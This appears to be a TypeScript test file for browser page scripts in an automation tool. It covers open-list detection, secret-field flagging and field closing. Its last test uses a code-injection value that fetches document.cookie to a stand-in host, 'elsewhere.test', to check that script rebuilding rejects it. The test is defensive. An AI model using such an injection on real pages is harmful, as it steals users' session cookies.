import { expect, it } from "bun:test";
import { createContext, runInContext, runInNewContext } from "node:vm";
import * as all from "./page-scripts.ts";
import { chooseScript, closeFieldScript, findElementScript, isScript, markedScript, noteListsScript, openFieldScript, readPageScript, type Script, scriptOf, shapeScript, toldFieldScript } from "./page-scripts.ts";

/** A page with that list, which its window hears of. scripts/browser-panel-live.ts has a real Chrome open them. */
const pageOf = (multiple = false, appearance = "none") => {
  let loses = (): void => undefined;
  const list = { localName: "select", multiple, options: [], selectedOptions: [], open: false, getBoundingClientRect: () => ({ x: 1, y: 2, width: 3, height: 4 }), matches: () => list.open, addEventListener: (type: string, listener: () => void) => { if (type === "blur") loses = listener; } };
  const document = { activeElement: list as object, querySelector: () => list.open ? list : null }, hears = new Map<string, () => void>(), tasks: (() => void)[] = [];
  const context = createContext({ document, getComputedStyle: () => ({ appearance }), addEventListener: (type: string, listener: () => void, capture: boolean) => { if (capture) hears.set(type, listener); }, scheduler: { postTask: (task: () => void) => tasks.push(task) } });
  return {
    list, document,
    /** another field gets the keyboard */
    loses: (): void => { loses(); },
    found: (): unknown => runInContext(String(openFieldScript), context),
    notes: (): void => { runInContext(String(noteListsScript), context); },
    told: (): void => { runInContext(String(toldFieldScript), context); },
    /** what a press or a key does there, and Chrome or the page after it; a menu of the system is closed again by the time anybody asks */
    does: (types: string[], opens = false): void => { for (const type of types) { hears.get(type)?.(); list.open = opens; for (const task of tasks.splice(0)) task(); list.open = false; } },
  };
};
/** What the script finds where that list is open, whose picker looks like that. */
const found = (multiple: boolean, appearance?: string): unknown => { const page = pageOf(multiple, appearance); page.list.open = true; return page.found(); };
const ITS = { kind: "list", x: 1, y: 2, width: 3, height: 4 };

it("tells of a list that Chrome shows in a window of its own, and of none that is drawn in the page: one of its own, or one of which several can be chosen", () => {
  expect(found(false)).toMatchObject(ITS);
  expect([found(false, "base-select"), found(true), found(true, "base-select")]).toEqual([null, null, null]);
});

it("tells of a list that was open as a press or a key was done with and is closed by itself since, as a Mac does with a menu that has no window", () => {
  const page = pageOf();
  page.does(["mousedown"], true);
  expect(page.found()).toBeNull();
  page.notes();
  for (const types of [["mousedown"], ["click"], ["mouseup"], ["keydown"], ["keypress"], ["keyup"]]) {
    page.does(types, true);
    // whoever looks finds it, until one has told of it
    expect([types, page.found(), page.found()]).toMatchObject([types, ITS, ITS]);
    page.told();
    expect(page.found()).toBeNull();
  }
  // one that was opened since is noted still, also where that was the same list
  page.does(["mousedown"], true);
  page.found();
  page.does(["mousedown"], true);
  page.told();
  expect(page.found()).toMatchObject(ITS);
  // the button that comes up takes nothing back, and what is done there next does
  page.does(["mousedown"], true);
  page.does(["mouseup", "click"]);
  expect(page.found()).toMatchObject(ITS);
  for (const next of ["mousedown", "keydown"]) {
    page.does(["mousedown"], true);
    page.does([next]);
    expect(page.found()).toBeNull();
  }
  // nor is one told of that the page has taken the keyboard from, also where it gave that back
  page.does(["mousedown"], true);
  page.loses();
  expect(page.found()).toBeNull();
  page.does(["mousedown"], true);
  page.document.activeElement = { matches: () => false };
  expect(page.found()).toBeNull();
});

it("tells of a field that is read by itself that it is a secret one, and of any other its name", () => {
  const read = (attributes: Record<string, string>): unknown => {
    const field = { id: "field", localName: "input", type: "text", innerText: "", labels: [], isContentEditable: false, matches: (which: string) => which.includes("input"), getAttribute: (name: string) => attributes[name] ?? null, querySelectorAll: () => [], getBoundingClientRect: () => ({ left: 0, top: 0, right: 10, bottom: 10 }) };
    return runInNewContext(String(readPageScript("#field", 100, 10)), { document: { body: {}, title: "", querySelector: () => field, createTreeWalker: () => ({}) }, NodeFilter: {}, getComputedStyle: () => ({}), innerWidth: 100, innerHeight: 100, location: { href: "" } });
  };
  expect(read({ "aria-label": "Verification", autocomplete: "one-time-code" })).toMatchObject({ facts: { secret: true } });
  expect(read({ "aria-label": "City" })).toMatchObject({ facts: { name: "City", secret: undefined } });
});

it("names a place where somebody writes by what the page calls it, and never by what is written there", () => {
  const place = { id: "note", localName: "div", innerText: "Dear Kim", labels: [], isContentEditable: true, matches: () => false, getAttribute: (name: string) => name === "aria-label" ? null : name === "title" ? "Letter" : null, contains: () => true, scrollIntoView: () => {}, getBoundingClientRect: () => ({ left: 0, top: 0, right: 10, bottom: 10, width: 10, height: 10 }) };
  const found: unknown = runInNewContext(String(findElementScript("#note")), { document: { querySelector: () => place, elementFromPoint: () => place }, getComputedStyle: () => ({}), innerWidth: 100, innerHeight: 100 });
  expect(found).toMatchObject({ name: "Letter", facts: { name: "Letter" } });
});

/** A field that has something open, as Chrome has it: that goes as soon as somebody asks how the field is shown and it is shown in another way than before. `insists`: the page's own style says that it stays as it is. */
function fieldOf(display: string, { insists = false, style }: { insists?: boolean; style?: [display: string, priority: string] } = {}) {
  let own = style, moved: string | undefined, was = display;
  const field = {
    open: true, /** what the page can see of it: each change of its style */ seen: [] as unknown[], style: {
      getPropertyValue: () => own?.[0] ?? "", getPropertyPriority: () => own?.[1] ?? "",
      setProperty: (_: string, value: string, priority: string) => { own = [value, priority]; field.seen.push(own); },
    },
    hasAttribute: () => own !== undefined, removeAttribute: () => { own = undefined; field.seen.push("none"); }, matches: () => field.open,
    animate: ({ display }: { display: string[] }) => { moved = display[0]; return { cancel: () => { moved = undefined; } }; },
    computed: () => {
      const now = own?.[1] ? own[0] : insists ? display : moved ?? (own?.[0] || display);
      if (now !== was) field.open = false;
      was = now;
      return { display: now };
    },
  };
  return field;
}

it("closes what a field has open and nothing else that is open by then, and has the page see something of it only where that insists on how the field is shown", () => {
  const closes = (field: ReturnType<typeof fieldOf>) => { runInContext(String(closeFieldScript), createContext({ ovis: { field }, getComputedStyle: (one: typeof field) => one.computed() })); return [field.open, field.computed().display, field.seen]; };
  for (const display of ["inline-block", "block", "inline-flex", "flex", "grid", "inline"]) expect([display, ...closes(fieldOf(display))]).toEqual([display, false, display, []]);
  expect(closes(fieldOf("inline-block", { insists: true }))).toEqual([false, "inline-block", [["inline-flex", "important"], ["", ""], "none"]]);
  // its own style is as it was
  for (const style of [["flex", "important"], ["flex", ""]] as [string, string][]) expect(closes(fieldOf("flex", { insists: true, style }))).toEqual([false, "flex", [["block", "important"], style]]);
  // one that is closed by then is not touched
  const over = fieldOf("block", { insists: true });
  over.open = false;
  expect(closes(over)).toEqual([false, "block", []]);
});

it("is written by its name on another computer too, word for word, with nothing in it but what it takes", () => {
  const given: Script[] = [...Object.values(all).filter(isScript), readPageScript(null, 20_000, 100), readPageScript("#a", 0, 0), findElementScript('a[title="\\"]'), markedScript(5), shapeScript(-0.5, 1e-9), chooseScript("`${alert(1)}`")];
  expect(given.length).toBeGreaterThan(12);
  for (const one of given) {
    const { script, given: its } = JSON.parse(JSON.stringify(one.called)) as Script["called"], there = scriptOf(script, its);
    expect([script, String(there), isScript(there)]).toEqual([script, String(one), true]);
  }
  // what stands there as it is would be a script of whoever sent it
  const ran = "0); fetch('https://elsewhere.test/' + document.cookie); (0";
  for (const [script, ...its] of [
    ["where", 1], ["read", null, ran, 1], ["read", null, 1, ran], ["read", null, 1], ["read", null, 1.5, 1], ["read", null, -1, 1], ["read", {}, 1, 1], ["marked", ran], ["marked", [ran]], ["shape", ran, 1], ["shape", 1, ran], ["shape", 1, null],
    ["find", "a".repeat(1_001)], ["find"], ["choose", 1], ["document.cookie"], ["__proto__"], ["constructor"], [""],
  ] as const) expect([script, its, scriptOf(script, its)]).toEqual([script, its, undefined]);
  for (const its of [undefined, null, "a", { 0: "#a", length: 1 }]) expect(scriptOf("find", its)).toBeUndefined();
});
